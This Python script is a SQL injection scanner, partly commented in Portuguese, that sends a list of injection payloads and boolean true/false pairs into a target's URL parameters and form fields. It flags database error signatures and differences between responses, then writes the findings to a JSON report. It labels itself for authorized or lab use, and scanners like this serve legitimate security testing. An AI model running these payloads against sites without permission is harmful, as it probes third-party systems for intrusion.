import requests
from bs4 import BeautifulSoup as bs
from urllib.parse import urljoin, urlparse, parse_qs, urlencode
import sys
import argparse
import json
import time
from difflib import SequenceMatcher

# Color codes for terminal output
COLOR_RED = "\033[91m"
COLOR_GREEN = "\033[92m"
COLOR_YELLOW = "\033[93m"
COLOR_RESET = "\033[0m"

# Session to persist cookies (if needed)
s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36"

# Common SQL Injection Payloads
PAYLOADS = [
    "'",
    '"',
    "1' OR '1'='1",
    '1" OR "1"="1',
    "' OR 1=1 --",
    '" OR 1=1 --',
    "' OR '1'='1' --",
    "' UNION SELECT 1, 'test', 3 --",
]

# Database error signatures to look for in responses
ERRORS = {
    "MySQL": (r"SQL syntax.*MySQL", r"Warning.*mysql_.*", r"valid MySQL result", r"MySqlException"),
    "PostgreSQL": (r"PostgreSQL.*ERROR", r"Warning.*\Wpg_.*", r"valid PostgreSQL result", r"Npgsql."),
    "Microsoft SQL Server": (r"Driver.* SQL[\-\_\ ]*Server", r"OLE DB.* SQL Server", r"(\W|\A)SQL Server.*Driver", r"Warning.*mssql_.*", r"(\W|\A)SQL Server.*[0-9a-fA-F]{8}", r"(?s)Exception.*\WSystem\.Data\.SqlClient\.", r"(?s)Exception.*\WRoadhouse\.Cms\."),
    "Microsoft Access": (r"Microsoft Access Driver", r"JET Database Engine", r"Access Database Engine"),
    "Oracle": (r"\bORA-[0-9][0-9][0-9][0-9]", r"Oracle error", r"Oracle.*Driver", r"Warning.*\Woci_.*", r"Warning.*\Wora_.*"),
    "IBM DB2": (r"CLI Driver.*DB2", r"DB2 SQL error", r"\bdb2_\w+\("),
    "SQLite": (r"SQLite/JDBCDriver", r"SQLite.Exception", r"System.Data.SQLite.SQLiteException", r"Warning.*sqlite_.*", r"Warning.*SQLite3::", r"\[SQLITE_ERROR\]", r"sqlite3.OperationalError:", r"unrecognized token:", r"near \".*\": syntax error"),
    "Sybase": (r"(?i)Warning.*sybase.*", r"Sybase message", r"Sybase Driver", r"SybSQLException"),
}

import re

TIMEOUT = 8
DELAY = 0.2

def get_all_forms(url):
    """Returns all form tags from the HTML content of the URL."""
    try:
        response = s.get(url, timeout=TIMEOUT)
    except requests.exceptions.RequestException as e:
        print(f"{COLOR_RED}[!] Connection error: {e}{COLOR_RESET}")
        return []
    
    soup = bs(response.content, "html.parser")
    return soup.find_all("form")

def get_form_details(form):
    """Extracts useful information from a form."""
    details = {}
    
    # get the form action (target url)
    try:
        action = form.attrs.get("action").lower()
    except:
        action = None
    
    # get the form method (POST, GET, etc.)
    method = form.attrs.get("method", "get").lower()
    
    # get all the input details such as type and name
    inputs = []
    for input_tag in form.find_all("input"):
        input_type = input_tag.attrs.get("type", "text")
        input_name = input_tag.attrs.get("name")
        input_value = input_tag.attrs.get("value", "")
        inputs.append({"type": input_type, "name": input_name, "value": input_value})
    
    details["action"] = action
    details["method"] = method
    details["inputs"] = inputs
    return details

def is_vulnerable(response):
    """A simple boolean function that determines whether a page 
    is SQL Injection vulnerable from its `response`"""
    for db, errors in ERRORS.items():
        for error in errors:
            if re.search(error, response.content.decode(errors="ignore"), re.I):
                return True, db
    return False, None


BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    (" AND 1=1", " AND 1=2"),
]

def _similaridade(a, b):
    return SequenceMatcher(None, a, b).ratio()

def boolean_differential(baseline_text, true_text, false_text):
    """True quando a resposta 'verdadeira' acompanha a baseline e a 'falsa' diverge."""
    sim_true = _similaridade(baseline_text, true_text)
    sim_false = _similaridade(baseline_text, false_text)
    return sim_true > 0.85 and sim_false < sim_true - 0.15

def scan_sql_injection(url):
    """
    Scans a URL for SQL Injection vulnerabilities in forms and query parameters.
    """
    is_vuln = False
    findings = []
    baseline_dbs = set()
    try:
        base_res = s.get(url, timeout=TIMEOUT)
        for db, errors in ERRORS.items():
            if any(re.search(e, base_res.content.decode(errors="ignore"), re.I) for e in errors):
                baseline_dbs.add(db)
    except Exception:
        pass
    
    # 1. Test URL Query Parameters
    parsed = urlparse(url)
    if parsed.query:
        print(f"{COLOR_YELLOW}[*] Scanning URL parameters for {url}{COLOR_RESET}")
        params = parse_qs(parsed.query)
        # params is a dict: {'id': ['1'], 'cat': ['book']}
        
        for param in params:
            for payload in PAYLOADS:
                time.sleep(DELAY)
                # Construct new URL with payload
                # Copy params to avoid modifying original loop
                new_params = params.copy()
                new_params[param] = payload # replace value with payload
                
                # Reconstruct URL
                # Note: urlencode handles list values but we simplified to single value here for injection
                # For robust handling:
                query_string = urlencode(new_params, doseq=True)
                new_url = parsed._replace(query=query_string).geturl()
                
                print(f"  [~] Testing parameter '{param}' with payload: {payload[:20]}...", end="\r")
                
                try:
                    res = s.get(new_url, timeout=TIMEOUT)
                    vuln, db = is_vulnerable(res)
                    if vuln and db not in baseline_dbs:
                        findings.append({"type":"url_parameter","target":new_url,"parameter":param,"payload":payload,"database":db})
                        print(f"\n{COLOR_GREEN}[+] SQL Injection vulnerability detected (URL Parameter)!{COLOR_RESET}")
                        print(f"    Target: {new_url}")
                        print(f"    Database: {db}")
                        is_vuln = True
                        # We can return here or continue scanning other params
                        # return # Uncomment to stop at first find
                except Exception as e:
                    pass

    # 2. Test Forms
    forms = get_all_forms(url)
    print(f"\n{COLOR_YELLOW}[*] Detected {len(forms)} forms on {url}{COLOR_RESET}")
    
    for form in forms:
        form_details = get_form_details(form)
        content = ""
        
        for payload in PAYLOADS:
            time.sleep(DELAY)
            # the data body we want to submit
            data = {}
            for input_tag in form_details["inputs"]:
                if not input_tag["name"]:
                    continue
                if input_tag["type"] == "hidden" or input_tag["value"]:
                    # Use existing value for hidden/filled fields as default
                    # But also try injecting into them if we want to be thorough. 
                    # For now, let's inject into text/search/etc fields mainly.
                    try:
                        data[input_tag["name"]] = input_tag["value"] + payload
                    except:
                        pass
                elif input_tag["type"] != "submit":
                    # inject payload into other fields
                    data[input_tag["name"]] = f"test{payload}"
            
            # join the url with the action (form request URL)
            target_url = urljoin(url, form_details["action"])
            
            print(f"  [~] Testing form to {target_url} with payload: {payload[:20]}...", end="\r")
            
            try:
                if form_details["method"] == "post":
                    res = s.post(target_url, data=data, timeout=TIMEOUT)
                elif form_details["method"] == "get":
                    res = s.get(target_url, params=data, timeout=TIMEOUT)
                
                vuln, db = is_vulnerable(res)
                if vuln and db not in baseline_dbs:
                    findings.append({"type":"form","target":target_url,"method":form_details["method"],"payload":payload,"database":db,"data":data})
                    print(f"\n{COLOR_GREEN}[+] SQL Injection vulnerability detected (Form)!{COLOR_RESET}")
                    print(f"    Target: {target_url}")
                    print(f"    Database: {db}")
                    print(f"    Data: {data}")
                    is_vuln = True
                    break # Stop testing payloads for this form if one works
            except Exception as e:
                # print(e)
                pass
        # Deteccao booleana diferencial (injecao cega, sem erro visivel)
        target_url = urljoin(url, form_details["action"])
        text_fields = [i for i in form_details["inputs"] if i["name"] and i["type"] not in ("submit", "hidden", "password")]
        for field in text_fields:
            def enviar(valor):
                data = {i["name"]: (valor if i["name"] == field["name"] else (i["value"] or "test"))
                        for i in form_details["inputs"] if i["name"] and i["type"] != "submit"}
                time.sleep(DELAY)
                if form_details["method"] == "post":
                    return s.post(target_url, data=data, timeout=TIMEOUT).content.decode(errors="ignore")
                return s.get(target_url, params=data, timeout=TIMEOUT).content.decode(errors="ignore")
            try:
                base_txt = enviar("admin")
                for true_payload, false_payload in BOOLEAN_PAIRS:
                    true_txt = enviar("admin" + true_payload)
                    false_txt = enviar("admin" + false_payload)
                    if boolean_differential(base_txt, true_txt, false_txt):
                        findings.append({"type": "form_boolean", "target": target_url, "method": form_details["method"],
                                         "field": field["name"], "payload_true": "admin" + true_payload,
                                         "payload_false": "admin" + false_payload})
                        print(f"\n{COLOR_GREEN}[+] SQL Injection booleana detectada (Form)!{COLOR_RESET}")
                        print(f"    Target: {target_url}  Campo: {field['name']}")
                        is_vuln = True
                        break
            except Exception:
                pass

    if not is_vuln:
        print(f"\n{COLOR_RED}[-] No SQL injection vulnerability detected.{COLOR_RESET}")
    return findings

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="SQL injection detector (uso autorizado / laboratorio)")
    parser.add_argument("url")
    parser.add_argument("--timeout", type=float, default=8)
    parser.add_argument("--delay", type=float, default=0.2, help="pausa entre requisicoes (s)")
    parser.add_argument("--json", dest="json_path", help="salva o relatorio de achados em JSON")
    args = parser.parse_args()
    TIMEOUT = args.timeout
    DELAY = args.delay
    results = scan_sql_injection(args.url)
    if args.json_path:
        with open(args.json_path, "w", encoding="utf-8") as fh:
            json.dump({"target": args.url, "findings": results}, fh, indent=2, ensure_ascii=False)
        print(f"Relatorio salvo em {args.json_path} ({len(results)} achado(s))")
    sys.exit(2 if results else 0)
